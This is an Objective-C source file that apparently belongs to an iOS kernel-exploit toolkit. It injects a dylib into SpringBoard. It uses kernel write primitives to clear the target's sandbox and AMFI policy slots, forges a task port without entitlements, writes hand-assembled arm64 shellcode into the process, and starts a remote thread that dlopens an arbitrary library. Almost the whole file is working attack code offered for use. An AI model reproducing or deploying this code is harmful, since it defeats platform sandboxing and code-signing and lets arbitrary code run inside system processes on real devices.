//
//  sb_inject.m — remote thread injection into SpringBoard via a forged task port.
//
//  Pipeline (no task_for_pid, no entitlement, no jailbreak):
//    1. drop the target credential's sandbox + AMFI slots so it may read our
//       dylib out of the app container
//    2. splice a port whose ip_kobject is the target task (KXP)
//    3. mach_vm_allocate / write / protect a stub into the target
//    4. thread_create_running() the stub; it calls pthread_create(dlopen(path))
//       and then suspends itself so no thread spins
//
//  Only functions from the dyld shared cache are called from the stub, which is
//  why the same addresses are valid in the remote process (the shared cache is
//  mapped at one address for every process on the system).
//

#include "sb_inject.h"
#include "KXP.h"

#include <mach/mach.h>
#include <mach/mach_error.h>
#include <mach/vm_map.h>
#include <mach/thread_act.h>
#include <mach/arm/thread_status.h>
#include <dlfcn.h>
#include <pthread.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#include "vendor/kexploit/offsets.h"

/* iOS SDK ships <mach/mach_vm.h> as an "#error" stub; declare the mach_vm_*
 * prototypes we use locally (same approach as KXP.m / KernelPrimitives.m). */
extern kern_return_t mach_vm_allocate(vm_map_t target,
                                      mach_vm_address_t *address,
                                      mach_vm_size_t size,
                                      int flags);
extern kern_return_t mach_vm_write(vm_map_t target,
                                   mach_vm_address_t address,
                                   vm_offset_t data,
                                   mach_msg_type_number_t dataCnt);
extern kern_return_t mach_vm_protect(vm_map_t target,
                                     mach_vm_address_t address,
                                     mach_vm_size_t size,
                                     boolean_t set_maximum,
                                     vm_prot_t new_protection);

/* --- remote layout (2 pages) ------------------------------------------- */
#define REMOTE_SIZE      0x8000
#define OFF_STUB         0x0000    /* RX page */
#define OFF_ENTRY        0x0100
#define OFF_PATH         0x0200
#define OFF_TSLOT        0x4010    /* RW page */
#define OFF_STACK_TOP    0x7FF0

/* --- aarch64 encoders -------------------------------------------------- */
static uint32_t *emit(uint32_t *p, uint32_t word) { *p = word; return p + 1; }

/* movz Xd, #imm16, lsl #(16*shift) */
static uint32_t *emit_movz(uint32_t *p, int rd, uint16_t imm, int shift)
{
    return emit(p, 0xD2800000u | ((uint32_t)shift << 21) |
                   ((uint32_t)imm << 5) | (uint32_t)rd);
}

/* movk Xd, #imm16, lsl #(16*shift) */
static uint32_t *emit_movk(uint32_t *p, int rd, uint16_t imm, int shift)
{
    return emit(p, 0xF2800000u | ((uint32_t)shift << 21) |
                   ((uint32_t)imm << 5) | (uint32_t)rd);
}

/* materialise a 64-bit constant into Xd */
static uint32_t *emit_mov_imm(uint32_t *p, int rd, uint64_t v)
{
    p = emit_movz(p, rd, (uint16_t)(v & 0xFFFF), 0);
    for (int s = 1; s < 4; s++) {
        uint16_t part = (uint16_t)((v >> (16 * s)) & 0xFFFF);
        if (part) p = emit_movk(p, rd, part, s);
    }
    return p;
}

/* stp x29, x30, [sp, #-0x10]! / ldp x29, x30, [sp], #0x10 / mov x29, sp */
#define W_STP_FP_LR  0xA9BF7BFDu
#define W_LDP_FP_LR  0xA8C17BFDu
#define W_MOV_FP_SP  0x910003FDu
#define W_BLR_X16    0xD63F0200u
#define W_RET        0xD65F03C0u
#define W_B_SELF     0x14000000u
#define W_MOV_X0_0   0xD2800000u

static uint32_t *emit_blr(uint32_t *p, int rn)
{
    return emit(p, 0xD63F0000u | ((uint32_t)rn << 5));
}

/* --- stub builders ----------------------------------------------------- */

/* entry function, runs on a real pthread:
 *   void entry(void) { dlopen(path, RTLD_NOW); return; }
 */
static size_t build_entry(uint8_t *buf, uint64_t path_addr, uint64_t dlopen_addr)
{
    uint32_t *p = (uint32_t *)buf;
    p = emit(p, W_STP_FP_LR);
    p = emit(p, W_MOV_FP_SP);
    p = emit_mov_imm(p, 0, path_addr);          /* x0 = path        */
    p = emit_movz(p, 1, 2, 0);                  /* x1 = RTLD_NOW(2) */
    p = emit_mov_imm(p, 16, dlopen_addr);
    p = emit_blr(p, 16);
    p = emit(p, W_LDP_FP_LR);
    p = emit(p, W_RET);
    return (size_t)((uint8_t *)p - buf);
}

/* raw thread, entered by thread_create_running:
 *   pthread_create(&tslot, 0, entry, 0);
 *   thread_suspend(mach_thread_self());     // park, do not spin
 */
static size_t build_stub(uint8_t *buf, uint64_t tslot, uint64_t entry,
                         uint64_t pthread_create_addr,
                         uint64_t mach_thread_self_addr,
                         uint64_t thread_suspend_addr)
{
    uint32_t *p = (uint32_t *)buf;
    p = emit(p, W_STP_FP_LR);
    p = emit(p, W_MOV_FP_SP);
    p = emit_mov_imm(p, 0, tslot);              /* &pthread_t        */
    p = emit_movz(p, 1, 0, 0);                  /* x1 = NULL         */
    p = emit_mov_imm(p, 2, entry);              /* start_routine     */
    p = emit_movz(p, 3, 0, 0);                  /* arg = NULL        */
    p = emit_mov_imm(p, 16, pthread_create_addr);
    p = emit_blr(p, 16);
    p = emit_mov_imm(p, 16, mach_thread_self_addr);
    p = emit_blr(p, 16);                        /* x0 = thread port  */
    p = emit_mov_imm(p, 16, thread_suspend_addr);
    p = emit_blr(p, 16);                        /* suspend self      */
    p = emit(p, W_B_SELF);                      /* never reached     */
    return (size_t)((uint8_t *)p - buf);
}

/* --- step 1: open the target credential -------------------------------- */

int kxp_sb_open_up_pid(pid_t pid)
{
    if (pid <= 0) return KXP_ERR_ARG;
    uint64_t proc = kxp_proc_find(pid);
    if (!proc) return KXP_ERR_ARG;

    uint64_t label = kxp_proc_label(proc);
    if (!label) return KXP_ERR_ARG;

    uint64_t sbx = kxp_kread64(label + off_label_l_perpolicy_sandbox);
    uint64_t amf = kxp_kread64(label + off_label_l_perpolicy_amfi);
    printf("[SBX] pid %d label=0x%llx sandbox=0x%llx amfi=0x%llx\n",
           pid, label, sbx, amf);

    /* Both slots are "extensions" hanging off the label; zeroing the slot is
     * what makes the target stop consulting a policy that was compiled for a
     * different process. Read back and report, never assume. */
    /* Zone-safe: early_kwrite64 would span 0x20 bytes from +0x8/+0x10 and
     * overflow the 0x20-byte MAC Labels element. */
    if (sbx) kxp_label_slot_clear(label, off_label_l_perpolicy_sandbox);
    if (amf) kxp_label_slot_clear(label, off_label_l_perpolicy_amfi);

    uint64_t sbx2 = kxp_kread64(label + off_label_l_perpolicy_sandbox);
    uint64_t amf2 = kxp_kread64(label + off_label_l_perpolicy_amfi);
    printf("[SBX] after: sandbox=0x%llx amfi=0x%llx\n", sbx2, amf2);
    return (sbx2 == 0 && amf2 == 0) ? 0 : KXP_ERR_PRIMITIVE;
}

/* --- step 2..4: build, map, run ---------------------------------------- */

int kxp_sb_inject_pid(pid_t pid, const char *dylib_path)
{
    if (pid <= 0 || !dylib_path || !dylib_path[0]) return KXP_ERR_ARG;
    if (!kxp_kbase()) {
        printf("[SBX] bootstrap not done\n");
        return KXP_ERR_KBASE;
    }
    if (strlen(dylib_path) > 0x300) return KXP_ERR_ARG;

    void *dlopen_fn   = dlsym(RTLD_DEFAULT, "dlopen");
    void *pthread_fn  = dlsym(RTLD_DEFAULT, "pthread_create");
    void *threadself  = dlsym(RTLD_DEFAULT, "mach_thread_self");
    void *tsuspend    = dlsym(RTLD_DEFAULT, "thread_suspend");
    if (!dlopen_fn || !pthread_fn || !threadself || !tsuspend) {
        printf("[SBX] shared-cache symbol lookup failed\n");
        return KXP_ERR_ARG;
    }

    int rc = kxp_sb_open_up_pid(pid);
    if (rc) printf("[SBX] credential open-up returned %d (continuing)\n", rc);

    mach_port_t tp = kxp_task_port_for_pid(pid);
    if (tp == MACH_PORT_NULL) {
        printf("[SBX] forged task port rejected\n");
        return KXP_ERR_TASKPORT;
    }

    mach_vm_address_t base = 0;
    kern_return_t kr = mach_vm_allocate(tp, &base, REMOTE_SIZE, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) {
        printf("[SBX] mach_vm_allocate: %s\n", mach_error_string(kr));
        mach_port_deallocate(mach_task_self(), tp);
        return KXP_ERR_VMOP;
    }

    uint8_t page[REMOTE_SIZE];
    memset(page, 0, sizeof(page));
    uint64_t path_addr = base + OFF_PATH;

    size_t n_entry = build_entry(page + OFF_ENTRY, path_addr,
                                 (uint64_t)(uintptr_t)dlopen_fn);
    size_t n_stub  = build_stub(page + OFF_STUB, base + OFF_TSLOT,
                                base + OFF_ENTRY,
                                (uint64_t)(uintptr_t)pthread_fn,
                                (uint64_t)(uintptr_t)threadself,
                                (uint64_t)(uintptr_t)tsuspend);
    memcpy(page + OFF_PATH, dylib_path, strlen(dylib_path) + 1);

    kr = mach_vm_write(tp, base, (vm_offset_t)page, (mach_msg_type_number_t)sizeof(page));
    if (kr != KERN_SUCCESS) {
        printf("[SBX] mach_vm_write: %s\n", mach_error_string(kr));
        mach_port_deallocate(mach_task_self(), tp);
        return KXP_ERR_VMOP;
    }
    /* only the first page holds code; page 2 keeps the pthread_t slot and the
     * stack writable */
    kr = mach_vm_protect(tp, base, 0x4000, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);
    if (kr != KERN_SUCCESS) {
        printf("[SBX] mach_vm_protect: %s\n", mach_error_string(kr));
        mach_port_deallocate(mach_task_self(), tp);
        return KXP_ERR_VMOP;
    }

    arm_thread_state64_t st;
    memset(&st, 0, sizeof(st));
    /* arm64e SDK exposes opaque (PAC-signed) pc/sp/lr as void*;
     * plain arm64 exposes scalar __pc/__sp/__lr. Support both. */
#ifdef __arm64e__
    st.__opaque_pc = (void *)(uintptr_t)(base + OFF_STUB);
    st.__opaque_sp = (void *)(uintptr_t)((base + OFF_STACK_TOP) & ~0xFULL);
    st.__opaque_lr = (void *)(uintptr_t)0;
#else
    st.__pc = (uint64_t)(base + OFF_STUB);
    st.__sp = (uint64_t)((base + OFF_STACK_TOP) & ~0xFULL);
    st.__lr = 0;
#endif
    st.__cpsr = 0;

    thread_act_t thr = MACH_PORT_NULL;
    kr = thread_create_running(tp, ARM_THREAD_STATE64,
                               (thread_state_t)&st, ARM_THREAD_STATE64_COUNT, &thr);
    if (kr != KERN_SUCCESS) {
        printf("[SBX] thread_create_running: %s\n", mach_error_string(kr));
        mach_port_deallocate(mach_task_self(), tp);
        return KXP_ERR_VMOP;
    }

    printf("[SBX] pid %d: base=0x%llx stub=%zuB entry=%zuB path=%s\n",
           pid, (unsigned long long)base, n_stub, n_entry, dylib_path);

    if (MACH_PORT_VALID(thr)) mach_port_deallocate(mach_task_self(), thr);
    mach_port_deallocate(mach_task_self(), tp);
    return 0;
}

int kxp_sb_inject_name(const char *proc_name, const char *dylib_path)
{
    if (!proc_name) return KXP_ERR_ARG;
    uint64_t proc = kxp_proc_find_name(proc_name);
    if (!proc) {
        printf("[SBX] no proc named %s\n", proc_name);
        return KXP_ERR_ARG;
    }
    pid_t pid = kxp_proc_pid(proc);
    printf("[SBX] %s -> pid %d proc 0x%llx\n", proc_name, pid,
           (unsigned long long)proc);
    return kxp_sb_inject_pid(pid, dylib_path);
}

int kxp_sb_inject(const char *dylib_path)
{
    return kxp_sb_inject_name("SpringBoard", dylib_path);
}
